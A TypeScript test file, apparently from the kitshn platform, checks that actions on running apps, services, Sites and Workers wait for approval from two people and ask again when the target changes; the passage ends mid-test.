// What needs the approvals of several people, part two: running and new apps, services, and an hour on a machine.
import {
  DOOR_REFUSAL,
  EACH_ASKS,
  type JsonObject,
  KERNEL_SETS,
  KITSHN_ROOM_ID,
  type MemberId,
  buildGraph,
  notAsked,
  openUploads,
  PAGE_HEADER,
  REQUEST_HEADER,
  YES_HEADER,
} from "@kitshn/core";
import { describe, expect, it, vi } from "vitest";
import { V3_PROTOCOL, noSuchJob } from "../../daemon/src/v3/protocol.ts";
import { base64Of, concatBytes, sshString, utf8 } from "../../kitshn/src/ssh-agent.ts";
import { IDENTITY_SWITCH_KEY } from "../src/v3/db/identity-migration.ts";
import {
  addMemberEdge,
  putCard,
  putJob,
  putMember,
  putMeta,
  putPluginKv,
  putRoom,
  putWire,
} from "../src/v3/db/store.ts";
import { card } from "../src/v3/db/testkit.ts";
import { ConnectBridge, DAEMON_EXPOSURES_KIND } from "../src/v3/kernel/connect.ts";
import { currentProjection } from "../src/v3/kernel/external-projection.ts";
import { newMachineKey } from "@kitshn/core/machine";
import { loadGraph } from "../src/v3/kernel/graph.ts";
import { daemonTunnels, exposureScopeKey } from "../src/v3/kernel/hosts.ts";
import { looksToEnd, openLooks } from "../src/v3/kernel/looks.ts";
import { PAUSE_MODE_KEY } from "../src/v3/kernel/op.ts";
import { type Holds, type RunsOn, allOf, lookEndsAt, revokedJobs } from "../src/v3/kernel/passes.ts";
import { saveRecipe } from "../src/v3/kernel/recipes.ts";
import { readState } from "../src/v3/kernel/state.ts";
import { terminalPage } from "../src/v3/kernel/terminal-page.ts";
import { serviceStops } from "../src/v3/kernel/workload-placement.ts";
import { ProductionKitshnV3 } from "../src/v3/worker.ts";
import { manifestOf, sha256 } from "./site.ts";
import {
  type Answer,
  CALLERS,
  DAY,
  FILES,
  type Fixture,
  HOUR,
  RECIPE,
  TWO,
  approval,
  asks,
  both,
  byRun,
  kept,
  kimVerifies,
  machineOf,
  once,
  outcomes,
  scenario,
} from "./two-approvals.ts";

describe("running apps under a share that needs two approvals", () => {
  /** An app of each kind on the machine box. */
  const running = (f: Fixture) => {
    const place = { id: "box", roomId: "garden", capabilities: { place: { name: "box" } } };
    putCard(f.sql, card("box", place));
    const on = (id: string, workload: JsonObject) =>
      putCard(f.sql, card(id, { roomId: "garden", placeId: "box", capabilities: { workload } }));
    const deploy = {
      activeRelease: "20261221100000-bbbbbbb",
      retainedReleases: ["20261221100000-bbbbbbb", "20261220100000-aaaaaaa"],
      strategy: "recreate",
      commit: null,
      at: 1,
    };
    on("shop", { driver: "compose", hostname: "shop.example.com", deploy });
    on("svc", { driver: "service", hostnames: ["svc.example.com"] });
    on("pages", { driver: "site", hostnames: ["pages.example.com"] });
    const call = (plugin: string, names: string[], workload: string[]) => ({
      plugin,
      version: "3.0.0",
      external: false,
      capability: { workload },
      ops: names.map((name) => ({ name: plugin + "." + name, mode: "call", level: "control" })),
    });
    f.sites.plugins = [
      call("compose", ["restart", "rollback", "remove"], ["compose"]),
      call("service", ["start", "stop", "remove"], ["service"]),
      call("site", ["rollback", "remove"], ["site"]),
    ];
    saveRecipe(f.storage, "42", "acme/shop", { at: 1, ...RECIPE });
  };
  const shop = { cardId: "shop" };
  const ended = (
    f: Fixture,
    kind: "backup" | "deploy",
    state: "failed" | "succeeded",
    cardId = "shop",
    at = Date.now(),
  ) =>
    putJob(f.sql, {
      id: [cardId, kind, state, at].join(),
      placeId: "box",
      cardId,
      kind,
      caller: "owner",
      state,
      progress: { runId: state },
      summary: null,
      createdAt: at,
      endedAt: at,
    });

  scenario("asks nobody for a redeploy that needs GitHub when kitshn has no GitHub App", async (f) => {
    const workload = { driver: "cf-worker", script: "api", repoId: "42" };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    f.github.configured = false;
    const send = (who: string) => f.op(who, "deploy.redeploy", { cardId: "api" });
    expect(await send("owner")).toMatchObject({ ok: true, data: { mode: "cli-required" } });
    const asked = await send("bot");
    if (asked.askId) {
      await both(f, asked.askId);
      const done = await send("bot");
      expect(asked.askId, JSON.stringify(done)).toBeUndefined();
    }
  });

  scenario(
    "rolls back after one approval to the named release, and lets the machine choose without one",
    async (f) => {
      running(f);
      f.share([approval("owner")]);
      const send = (who: string) => f.op(who, "compose.rollback", shop);
      const asked = await send("bot");
      expect(
        await f.op("owner", "ask.answer", {
          askId: asked.askId,
          answer: "approve",
          duration: "once",
          targetScope: "card",
          opScope: "op",
        }),
      ).toMatchObject({ ok: true });
      expect(await send("bot")).toMatchObject({ ok: true });
      expect(f.sites.inputs[0]).toMatchObject({ releaseTag: "20261220100000-aaaaaaa" });
      expect(await send("bot")).toMatchObject(asks);
      expect(await send("owner")).toMatchObject({ ok: true });
      expect(f.sites.inputs[1]).not.toHaveProperty("releaseTag");
    },
  );

  scenario("makes one backup when two calls come at once and a result comes twice", async (f) => {
    running(f);
    const send = () => f.op("bot", "backup.run", shop);
    await both(f, (await send()).askId);
    const attempts = await Promise.all([send(), send()]);
    const done = attempts.filter((a) => a.ok);
    expect(done).toHaveLength(1);
    const id = done[0]!.data.jobId;
    f.restart();
    f.finishBackup(id, true);
    f.finishBackup(id, false);
    expect(f.sql.exec("SELECT state FROM jobs WHERE id=?", id).one().state).toBe("succeeded");
    expect(f.sites.calls).toEqual(["backup"]);
  });

  scenario("stores the recipe of a service from source on the approval of its deploy", async (f) => {
    running(f);
    f.share([approval("owner")], { who: "shop" });
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [{ name: "service.publish", mode: "session", level: "control" }],
      },
    ];
    const send = () =>
      f.run("9", FILES, {
        name: "service.publish",
        input: {
          cardId: "svc",
          command: ["bot"],
          key: "a".repeat(43),
          files: { count: 1, digest: "a".repeat(64) },
          envNames: [],
        },
      });
    const ask = await send();
    expect(ask).toMatchObject(asks);
    expect(
      await f.op("owner", "ask.answer", {
        askId: ask.askId,
        answer: "approve",
        duration: "once",
        targetScope: "card",
        opScope: "op",
      }),
    ).toMatchObject({ ok: true });
    const started = await send();
    expect(started, "start " + JSON.stringify(started.error)).toMatchObject({ ok: true });
    f.report(started.data.jobId, { kind: "start" });
    f.report(started.data.jobId, { kind: "exit", code: 0, signal: null });
    const apps = { app: { service: { command: ["bot"] } } };
    const answer = await f.run("9", FILES, {
      name: "deploy.recipe_save",
      input: { ...RECIPE, apps, cards: { app: "svc" } },
    });
    expect(answer, "save " + JSON.stringify(answer)).toMatchObject({ ok: true });
  });

  scenario("asks again for a redeploy when its workflow would run on another branch", async (f) => {
    const workload = { driver: "cf-worker", script: "api", repoId: "42", appKey: "app" };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    const set = (branch: string) =>
      saveRecipe(f.storage, "42", "acme/shop", {
        ...RECIPE,
        at: 1,
        apps: { app: { branch } },
        cards: { app: "api" },
      });
    set("main");
    const send = () => f.op("bot", "deploy.redeploy", { cardId: "api" });
    await both(f, (await send()).askId);
    set("next");
    const again = await send();
    expect(f.github.started, JSON.stringify(again)).toEqual([]);
    expect(again).toMatchObject(asks);
  });

  scenario("rolls back once, also over a restart and a repeated call", async (f) => {
    running(f);
    const send = async (id = crypto.randomUUID()) =>
      (
        await f.post("bot", "/op/compose.rollback", JSON.stringify(shop), { "x-kitshn-request-id": id })
      ).json<Answer>();
    const id = crypto.randomUUID();
    await both(f, (await send(id)).askId);
    f.restart();
    expect(await send(id)).toMatchObject({ ok: true });
    f.restart();
    expect((await send(id)).ok).toBe(false);
    expect(await send()).toMatchObject(asks);
    expect(f.sites.calls).toEqual(["compose.rollback"]);
    expect(f.sites.inputs[0]).toMatchObject({ releaseTag: "20261220100000-aaaaaaa" });
  });

  for (const people of [TWO, [approval("owner")]])
    scenario(
      `service.remove asks again when a newer version came from source (${people.length})`,
      async (f) => {
        running(f);
        f.share(people);
        const publish = (at: number) =>
          putJob(f.sql, {
            id: "publish-" + at,
            cardId: "svc",
            placeId: "box",
            kind: "session",
            caller: "owner",
            state: "succeeded",
            summary: "service.publish",
            progress: {},
            createdAt: at,
            endedAt: at,
          });
        publish(10000);
        const remove = () => f.op("bot", "service.remove", { cardId: "svc" });
        const { askId } = await remove();
        if (people.length === 2) await both(f, askId);
        else
          expect(
            await f.op("owner", "ask.answer", {
              askId,
              answer: "approve",
              duration: "once",
              targetScope: "card",
              opScope: "op",
            }),
          ).toMatchObject({ ok: true });
        publish(20000);
        const again = await remove();
        expect(f.sites.calls, JSON.stringify(again)).toEqual([]);
        expect(again).toMatchObject(asks);
      },
    );

  scenario("names the release of a Site that is active, and asks again for another one", async (f) => {
    running(f);
    const release = (revision: string, activated: string | null, current: 0 | 1) =>
      f.sql.exec(
        `INSERT INTO site_releases (revision,card_id,caller,request_id,manifest,state,current,plan,activated)
         VALUES (?,'pages','owner',?,'m',?,?,'{"placeId":"box"}',?)`,
        revision,
        revision,
        activated ? "confirmed" : "staging",
        current,
        activated,
      );
    release("20261224100000123-aaaaaaa", "{}", 1);
    const remove = () => f.op("bot", "site.remove", { cardId: "pages" });
    const asked = await remove();
    const names = "Removes the version from 24 Dec 2026, 10:00:00 UTC.";
    expect((await f.view("jo", asked.askId!))!.effects).toContain(names);
    // Files that only arrived change nothing.
    release("20261224110000123-bbbbbbb", null, 0);
    expect((await remove()).askId).toBe(asked.askId);
    await both(f, asked.askId);
    f.sql.exec("UPDATE site_releases SET current=0 WHERE card_id='pages'");
    release("20261224120000123-ccccccc", "{}", 1);
    const next = await remove();
    expect(next).toMatchObject(asks);
    expect(next.askId).not.toBe(asked.askId);
    expect(f.sites.calls).toEqual([]);
  });

  scenario("does not name a version of a Site that never went live", async (f) => {
    running(f);
    const at = Date.UTC(2026, 11, 24, 10);
    putJob(f.sql, {
      id: "staged",
      cardId: "pages",
      placeId: "box",
      kind: "deploy",
      caller: "owner",
      state: "succeeded",
      summary: "site.deploy_bundle",
      progress: {},
      createdAt: at,
      endedAt: at,
    });
    const ask = await f.op("bot", "site.remove", { cardId: "pages" });
    expect((await f.view("jo", ask.askId!))!.effects).not.toContain(
      "Removes the version from 24 Dec 2026, 10:00:00 UTC.",
    );
  });

  scenario("asks again for a teardown when the Card runs another script", async (f) => {
    const remove = () => f.op("bot", "cf-app.teardown", { cardId: "api" });
    await both(f, (await remove()).askId);
    f.workers.live("other");
    const workload = { driver: "cf-worker", script: "other", hostnames: [] };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    const again = await remove();
    expect(f.workers.calls, JSON.stringify(again)).toEqual([]);
    expect(again).toMatchObject(asks);
  });

  scenario("asks again for a restore when the app runs on another machine", async (f) => {
    running(f);
    ended(f, "backup", "succeeded");
    const send = () => f.op("bot", "backup.restore", { ...shop, runId: "succeeded", paths: ["data"] });
    await both(f, (await send()).askId);
    putCard(f.sql, card("second", { roomId: "garden", capabilities: { place: { name: "second" } } }));
    const workload = { driver: "compose", hostname: "shop.example.com" };
    putCard(f.sql, card("shop", { roomId: "garden", placeId: "second", capabilities: { workload } }));
    const again = await send();
    expect(f.sites.calls, JSON.stringify(again)).toEqual([]);
    expect(again).toMatchObject(asks);
  });

  scenario("restores once, also when the machine was away and kitshn started again", async (f) => {
    running(f);
    ended(f, "backup", "succeeded");
    const input = { ...shop, runId: "succeeded", paths: ["data"] };
    const send = async (id = crypto.randomUUID()) =>
      (
        await f.post("bot", "/op/backup.restore", JSON.stringify(input), { "x-kitshn-request-id": id })
      ).json<Answer>();
    await both(f, (await send()).askId);
    f.restart();
    f.sites.offline = true;
    expect((await send()).error?.code).toBe("offline");
    f.sites.offline = false;
    const id = crypto.randomUUID();
    const done = await send(id);
    expect(done).toMatchObject({ ok: true });
    f.restart();
    expect((await send(id)).error?.message).toContain("committed");
    expect(await send()).toMatchObject(asks);
    expect(f.sites.calls).toEqual(["restore"]);
  });

  scenario("asks again for a redeploy when the app belongs to another repository", async (f) => {
    const set = (repoId: string) => {
      const workload = { driver: "cf-worker", script: "api", repoId };
      putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    };
    set("42");
    const send = () => f.op("bot", "deploy.redeploy", { cardId: "api" });
    await both(f, (await send()).askId);
    set("43");
    const again = await send();
    expect(f.github.started, JSON.stringify(again)).toEqual([]);
    expect(again).toMatchObject(asks);
  });

  for (const [name, input] of [
    ["service.remove", { cardId: "svc" }],
    ["site.remove", { cardId: "pages" }],
    ["compose.remove", { ...shop, volumes: false }],
    ["cf-app.teardown", { cardId: "api" }],
  ] as const)
    scenario(`${name} asks again when a newer version runs since the approvals`, async (f) => {
      running(f);
      ended(f, "deploy", "succeeded", input.cardId, Date.UTC(2026, 11, 24, 10));
      const remove = () => f.op("bot", name, input);
      const asked = await remove();
      expect((await f.view("jo", asked.askId!))!.effects).toContain(
        "Removes the version from 24 Dec 2026, 10:00:00 UTC.",
      );
      await both(f, asked.askId);
      ended(f, "deploy", "succeeded", input.cardId, Date.UTC(2026, 11, 24, 11));
      const next = await remove();
      expect(next).toMatchObject(asks);
      expect(next.askId).not.toBe(asked.askId);
    });

  scenario("starts no workflow for a redeploy when the access ends while GitHub answers", async (f) => {
    const workload = { driver: "cf-worker", script: "api", repoId: "42" };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities: { workload } }));
    const send = () => f.op("bot", "deploy.redeploy", { cardId: "api" });
    await once(f, "deploy.redeploy", { cardId: "api" }, /its GitHub workflow builds it again/);
    expect(f.github.started).toEqual(["42"]);
    await both(f, (await send()).askId);
    f.github.onResolve = () => void f.unshare();
    expect((await send()).error?.message).toContain("before it was done");
    expect(f.github.started).toEqual(["42"]);
  });

  for (const [name, input] of [
    ["compose.rollback", shop],
    ["deploy.redeploy", shop],
    ["backup.run", shop],
    ["backup.restore", { ...shop, runId: "run-1", paths: ["data"] }],
  ] as const)
    scenario(`${name} does nothing when the access ends while it prepares`, async (f) => {
      running(f);
      const send = () => f.op("bot", name, input);
      await both(f, (await send()).askId);
      // The approvals are used up first, and only then it reads keys.
      f.sql.exec(`CREATE TRIGGER pauses AFTER UPDATE OF closed ON request_parents
        BEGIN INSERT OR REPLACE INTO meta (key, value) VALUES ('${PAUSE_MODE_KEY}', 'pause'); END`);
      expect((await send()).error?.message).toContain("before it was done");
      expect(f.sites.calls).toEqual([]);
    });

  scenario("restarts, rolls back and removes an app once each", async (f) => {
    running(f);
    await once(f, "compose.restart", shop, /every service of the app/);
    await once(f, "compose.rollback", shop, /Starts the release of: 20 Dec 2026/);
    // The machine gets the release that the page named.
    expect(f.sites.inputs.at(-1)).toMatchObject({ releaseTag: "20261220100000-aaaaaaa" });
    await once(f, "deploy.redeploy", shop, /Starts the release that runs now again/);
    await once(f, "compose.remove", { ...shop, volumes: true }, /stops answering at: shop\.example\.com/);
  });

  scenario("starts, stops and removes a service and a Site on a machine once each", async (f) => {
    running(f);
    await once(f, "service.start", { cardId: "svc" }, /svc/);
    await once(f, "service.stop", { cardId: "svc" }, /stops answering at: svc\.example\.com/);
    await once(f, "service.remove", { cardId: "svc" }, /stops answering at: svc\.example\.com/);
    await once(f, "site.rollback", { cardId: "pages" }, /does not know which one/);
    await once(f, "site.remove", { cardId: "pages" }, /stops answering at: pages\.example\.com/);
  });

  for (const [cardId, remove, stays] of [
    ["shop", "compose.remove", /containers stay as they are, running or stopped.* images, its volumes/],
    ["svc", "service.remove", /process stays as it is, running or stopped.* data and its logs/],
    ["pages", "site.remove", /files, its earlier versions and its data stay/],
  ] as const)
    scenario(
      `says what stays on the machine when the card ${cardId} goes, and removes it after Undo`,
      async (f) => {
        running(f);
        const asked = await f.op("bot", "card.delete", { cardId });
        const page = (await f.view("jo", asked.askId!))!.effects;
        expect(page).toContainEqual(expect.stringMatching(stays));
        expect(page).toContain(`To remove the app too, call ${remove} before the card goes.`);
        // Only the clean-up at Cloudflare has an end, and it never reaches a machine.
        expect(page.join()).not.toContain("for good");
        const gone = await f.op("owner", "card.delete", { cardId });
        expect(gone, JSON.stringify(gone)).toMatchObject({ ok: true });
        expect(f.sites.calls).toEqual([]);
        const input = cardId === "shop" ? { cardId, volumes: false } : { cardId };
        expect((await f.op("owner", remove, input)).error?.code).toBe("not-found");
        const { changeId } = gone.data as { changeId: string };
        const back = await f.op("owner", "change.undo", { changeId });
        expect(back, JSON.stringify(back)).toMatchObject({ ok: true });
        // The machine still has the app, and says which release it removed.
        f.sites.compose = "20261221100000-bbbbbbb";
        const removed = await f.op("owner", remove, input);
        expect(removed, JSON.stringify(removed)).toMatchObject({ ok: true });
        expect(f.sites.calls).toEqual([remove]);
      },
    );

  scenario("backs up and restores an app, and takes a Worker down", async (f) => {
    running(f);
    await once(f, "backup.run", shop, /shop/);
    const restore = { ...shop, runId: crypto.randomUUID(), paths: ["data"] };
    await once(f, "backup.restore", restore, /keeps what is there now as another backup/);
    await once(f, "cf-app.teardown", { cardId: "api" }, /api/);
  });

  scenario("asks nobody for what could not work after the approvals", async (f) => {
    running(f);
    const refused = async (name: string, input: object, says: string) => {
      const { error, askId } = await f.op("bot", name, input);
      expect(askId, name).toBeUndefined();
      expect(error?.message, name).toContain(says);
    };
    await refused("compose.remove", shop, "volumes");
    await refused("compose.rollback", { ...shop, releaseTag: "20200101000000-ccccccc" }, "keeps no release");
    ended(f, "backup", "failed");
    await refused("backup.restore", { ...shop, runId: "failed", paths: ["data"] }, "did not succeed");
    f.sites.offline = true;
    await refused("backup.run", shop, "is not connected");
    f.sql.exec("DELETE FROM plugin_kv");
    await refused("compose.rollback", shop, "holds no stored recipe");
    await refused("deploy.redeploy", shop, "Run in its repo");
    expect(f.requests()).toEqual([]);
    // Whoever may not ask learns none of this.
    const { error } = await f.op("kim", "compose.rollback", shop);
    expect(error?.message).not.toContain("recipe");
  });

  scenario("asks again when the app changed since it said what gets lost", async (f) => {
    running(f);
    const remove = () => f.op("bot", "compose.remove", { ...shop, volumes: true });
    const asked = await remove();
    expect((await f.view("jo", asked.askId!))!.effects).toEqual([
      "It stops answering at: shop.example.com",
      "Deletes the volumes.",
      "kitshn keeps no backup of this app.",
    ]);
    ended(f, "backup", "failed");
    expect((await remove()).askId).toBe(asked.askId);
    await both(f, asked.askId);
    ended(f, "backup", "succeeded");
    const next = await remove();
    expect(next).toMatchObject(asks);
    expect(next.askId).not.toBe(asked.askId);
    expect((await f.view("jo", next.askId!))!.effects).toHaveLength(2);
    expect(f.sites.calls).toEqual([]);
  });
});

describe("a Worker under a share that needs two approvals", () => {
  scenario("asks nobody for what the list of refused kinds names", async (f) => {
    const cardId = "api";
    for (const [op, input] of [["site.deliveries", { cardId }]] as const) {
      const { what, why } = notAsked(op)!;
      const { error } = await f.op("bot", op, input);
      expect(error?.message, op).toContain(`kitshn refuses ${what}: ${why}.`);
    }
    expect(f.requests()).toEqual([]);
  });

  scenario("asks both once for the whole plan, and goes live once", async (f) => {
    const asked = await f.deployWorker();
    expect(asked).toMatchObject({ ok: false, identityRequest: true, askId: expect.any(String) });
    expect((await f.deployWorker()).askId).toBe(asked.askId);
    const seen = await f.view("jo", asked.askId!);
    expect(seen).toMatchObject({ op: "cf-app.deploy", state: "pending" });
    expect(seen!.effects).toContain(
      "Files · This request covers exactly these 2 files of the app, and no others.",
    );
    await f.approve("owner", asked.askId);
    expect((await f.deployWorker()).askId).toBe(asked.askId);
    expect(f.workers.calls.filter((each) => !each.startsWith("GET"))).toEqual([]);
    await f.approve("jo", asked.askId);

    const started = await f.deployWorker();
    expect(started).toMatchObject({ ok: true, data: { upload: [["/about.html", "/index.html"]] } });
    expect(f.requests()).toEqual(["consumed"]);
    expect(outcomes(f)).toEqual(["committed"]);
    await f.uploadWorker(started.data.upload);
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
    expect(outcomes(f)).toEqual(["confirmed"]);
    expect(f.workers.uploads).toHaveLength(1);
    expect(f.requests()).toEqual(["consumed"]);
    // The approvals are used up, so the same files ask again.
    expect(await f.deployWorker()).toMatchObject({ ok: false, identityRequest: true });
  });

  scenario("goes on after a break, without another approval", async (f) => {
    await both(f, (await f.deployWorker()).askId);
    await f.uploadWorker((await f.deployWorker()).data.upload);
    f.workers.fail = { at: "PUT /accounts/acct/workers/scripts/api", after: true };
    expect(await f.deployWorker()).toMatchObject({ ok: false });
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
    expect(f.workers.uploads).toHaveLength(1);
    expect(outcomes(f)).toEqual(["confirmed"]);
  });

  for (const [name, change] of [
    ["the share goes", (f: Fixture) => f.unshare()],
    ["an approver leaves", (f: Fixture) => f.dropOwner()],
    ["kitshn pauses", (f: Fixture) => f.pause(true)],
  ] as const)
    scenario(`stops when ${name} before it is live`, async (f) => {
      await both(f, (await f.deployWorker()).askId);
      const { data } = await f.deployWorker();
      expect(data.upload).toHaveLength(1);
      change(f);
      expect((await f.op("bot", "cf-app.assets_upload", { cardId: "api" }, "x")).ok).toBe(false);
      expect((await f.deployWorker()).ok).toBe(false);
      expect(f.workers.uploads).toEqual([]);
    });

  scenario("goes on after new shares, before and after its start", async (f) => {
    const { askId } = await f.deployWorker();
    await f.approve("owner", askId);
    f.shareWith("kim", { targetId: "api" });
    await f.approve("jo", askId);
    const { data } = await f.deployWorker();
    f.shareWith("everyone", { targetId: "api", level: "view" });
    await f.uploadWorker(data.upload);
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("asks again for another plan and after another version, and the older request ends", async (f) => {
    const first = await f.deployWorker();
    await both(f, first.askId);
    const other = await f.deployWorker(FILES, { module: "export default { other: true }" });
    expect(other).toMatchObject({ ok: false, identityRequest: true });
    expect(other.askId).not.toBe(first.askId);
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
    f.workers.live("api", "somebody-else");
    const again = await f.deployWorker(FILES, { module: "export default { other: true }" });
    expect(again.askId).not.toBe(other.askId);
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
  });

  scenario("asks again once when the second yes comes after another version went live", async (f) => {
    const first = await f.deployWorker();
    await f.approve("owner", first.askId);
    f.workers.live("api", "somebody-else");
    await f.approve("jo", first.askId);
    const next = await f.deployWorker();
    expect(next).toMatchObject({ ok: false, identityRequest: true });
    expect(next.askId).not.toBe(first.askId);
    // One new request, which both have to answer, and the old one can start nothing any more.
    expect((await f.deployWorker()).askId).toBe(next.askId);
    expect(f.requests()).toHaveLength(2);
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
    await f.approve("jo", next.askId);
    expect((await f.deployWorker()).askId).toBe(next.askId);
    expect(f.workers.uploads).toEqual([]);
    await f.approve("owner", next.askId);
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
  });

  scenario(
    "starts its workflow run again after the last approval, and asks nothing before the deploy",
    async (f) => {
      f.share(TWO, { who: "shop" });
      for (const [cardId, driver] of [
        ["api", "cf-worker"],
        ["site", "site"],
        ["app", "compose"],
      ]) {
        const input = { cardId, key: "app", hostnames: [], driver };
        expect(await f.run("9", FILES, { name: "deploy.ensure_card", input })).toMatchObject({
          ok: true,
          data: { created: false },
        });
      }
      const call = { name: "cf-app.deploy", input: await f.workerPlan() };
      const asked = await f.run("9", FILES, call);
      expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
      await both(f, asked.askId);
      await f.settle();
      expect(f.github.started).toEqual(["9"]);
      expect(await f.run("9", FILES, call)).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
    },
  );

  for (const [name, change] of [
    [
      "nobody can read the live version",
      (f: Fixture) => (f.workers.fail = { at: "/versions/", status: 503 }),
    ],
    [
      "another version goes live right after it",
      ({ workers }: Fixture) => {
        const upload = workers.upload;
        Object.assign(workers, {
          upload: async (...call: Parameters<typeof upload>) => {
            await upload(...call);
            workers.live("api", "somebody-else");
          },
        });
      },
    ],
  ] as const)
    scenario(`is not confirmed when ${name}`, async (f) => {
      await both(f, (await f.deployWorker()).askId);
      await f.uploadWorker((await f.deployWorker()).data.upload);
      change(f);
      expect((await f.deployWorker()).data).toEqual({ script: "api" });
      expect(outcomes(f)).toEqual(["committed"]);
    });

  scenario("uses no approvals up for a request ID that already has another request", async (f) => {
    const call = async () =>
      (
        await f.post("bot", "/op/cf-app.deploy", JSON.stringify(await f.workerPlan()), {
          "x-kitshn-request-id": "one",
        })
      ).json<Answer>();
    f.share([approval("owner")]);
    f.flags.enabled = false;
    expect((await call()).askId).toEqual(expect.any(String));
    f.flags.enabled = true;
    f.share(TWO);
    const other = await f.deployWorker();
    await both(f, other.askId);
    expect(await call()).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([null]);
    expect(await f.deployWorker()).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
  });

  scenario("is refused without such a share, before kitshn asks Cloudflare", async (f) => {
    f.unshare();
    expect(await f.deployWorker()).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.workers.calls).toEqual([]);
  });
});

describe("a new app under a share that needs two approvals", () => {
  const recipe = (driver: string, more: object = {}) => ({
    cardId: "web",
    key: "app",
    driver,
    hostnames: [],
    suggest: { room: "Garden" },
    ...more,
  });
  const ensure = (f: Fixture, driver = "site", more: object = {}) =>
    f.op("bot", "deploy.ensure_card", recipe(driver, more));
  /** Deploy machines with these machines. The owner controls them through the Room kitshn. */
  const machines = (f: Fixture, ...ids: string[]) => {
    const leaves = ids.map((id) => {
      putCard(f.sql, card(id, { roomId: "shed", capabilities: { place: { name: id } } }));
      putMember(f.sql, {
        kind: "leaf",
        id: "m-" + id,
        verifier: "place",
        externalId: id,
        body: { name: id },
      });
      return "m-" + id;
    });
    putMember(f.sql, { kind: "set", id: "label:deploy", body: { name: "Deploy machines" } });
    for (const leaf of leaves) addMemberEdge(f.sql, "label:deploy", leaf);
  };
  const place = (f: Fixture) =>
    f.sql.exec("SELECT place_id FROM cards WHERE id='web'").toArray()[0]?.["place_id"];
  const wires = (f: Fixture) =>
    f.sql
      .exec("SELECT who, level FROM wires WHERE target_kind='card' AND target_id='web' ORDER BY who")
      .toArray();
  const effects = async (f: Fixture, asked: Answer) => (await f.view("jo", asked.askId!))!.effects.join("\n");

  for (const [driver, deploy] of [
    ["site", (f: Fixture) => f.releaseOf("web", {}).deploy()],
    [
      "cf-worker",
      async (f: Fixture) => f.op("bot", "cf-app.deploy", { ...(await f.workerPlan()), cardId: "web" }),
    ],
    ["compose", (f: Fixture) => f.deployApp("a", {}, { cardId: "web", hostnames: ["web.example.com"] })],
  ] as const)
    scenario(`asks both once (${driver}), and then its files go live without them`, async (f) => {
      machines(f, "box");
      const hostnames = driver === "site" ? [] : ["web.example.com"];
      const make = () => ensure(f, driver, { hostnames });
      const asked = await make();
      expect(asked).toMatchObject(asks);
      expect((await make()).askId).toBe(asked.askId);
      const page = await effects(f, asked);
      expect(page).toContain(driver === "compose" ? "It runs on the machine box." : "It runs on Cloudflare.");
      expect(page).toContain("After this, bot deploys this app without asking any of you.");
      expect(page).not.toMatch(/containers|outside APIs/);
      await f.approve("owner", asked.askId);
      expect((await make()).askId).toBe(asked.askId);
      expect(place(f)).toBeUndefined();
      await f.approve("jo", asked.askId);
      expect(await make()).toMatchObject({
        ok: true,
        data: { created: true, roomId: "garden", placeId: driver === "compose" ? "box" : "place-edge" },
      });
      expect(outcomes(f)).toEqual(["confirmed"]);
      expect(wires(f)).toEqual([{ who: "bot", level: "control" }]);
      expect(await make()).toMatchObject({ ok: true, data: { created: false } });
      const next = await deploy(f);
      expect([next.error, next.askId]).toEqual([undefined, undefined]);
      expect(f.requests()).toEqual(["consumed"]);
    });

  scenario("asks for a new service only with a machine that its deployer may run commands on", async (f) => {
    machines(f, "box");
    const refused = await ensure(f, "service");
    expect(refused.error?.message).toContain("card:box");
    expect(f.requests()).toEqual([]);
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: { name: "box" } } }));
    f.changed();
    const asked = await ensure(f, "service");
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    expect(await ensure(f, "service")).toMatchObject({ ok: true, data: { created: true, placeId: "box" } });
    expect(await ensure(f, "service")).toMatchObject({ ok: true, data: { created: false } });
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("takes a machine that one of the approvers can give alone, and no other one", async (f) => {
    machines(f, "box");
    // Both control the Garden only.
    f.grant("garden", "kim");
    f.share([approval("jo"), approval("kim")]);
    const refused = await ensure(f, "compose");
    expect(refused.error?.message).toContain("needs control on card:box");
    expect(refused.error?.message).not.toContain("room:garden");
    // A right that asks for a passkey is not one that its holder can lend.
    f.grant("shed", "kim", { needsPasskey: true });
    expect(await ensure(f, "compose")).toMatchObject({ ok: false, error: { code: "refused" } });
    f.grant("shed", "kim", { asks: "owner" });
    expect(await ensure(f, "compose")).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([]);
    f.grant("shed", "kim");
    const asked = await ensure(f, "compose");
    expect(asked.error).toBeUndefined();
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    // Kim cannot give it any more, so the two approvals make nothing.
    f.grant("shed", "kim", { level: "view" });
    expect(await ensure(f, "compose")).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(place(f)).toBeUndefined();
  });

  scenario("needs more of the approver for settings of the machine itself", async (f) => {
    machines(f, "box");
    f.grant("garden", "kim");
    f.share([approval("jo"), approval("kim")]);
    f.grant("shed", "kim", { ops: ["deploy.*"] });
    expect((await ensure(f, "compose")).error).toBeUndefined();
    const more = { hostAccess: ["devices"] };
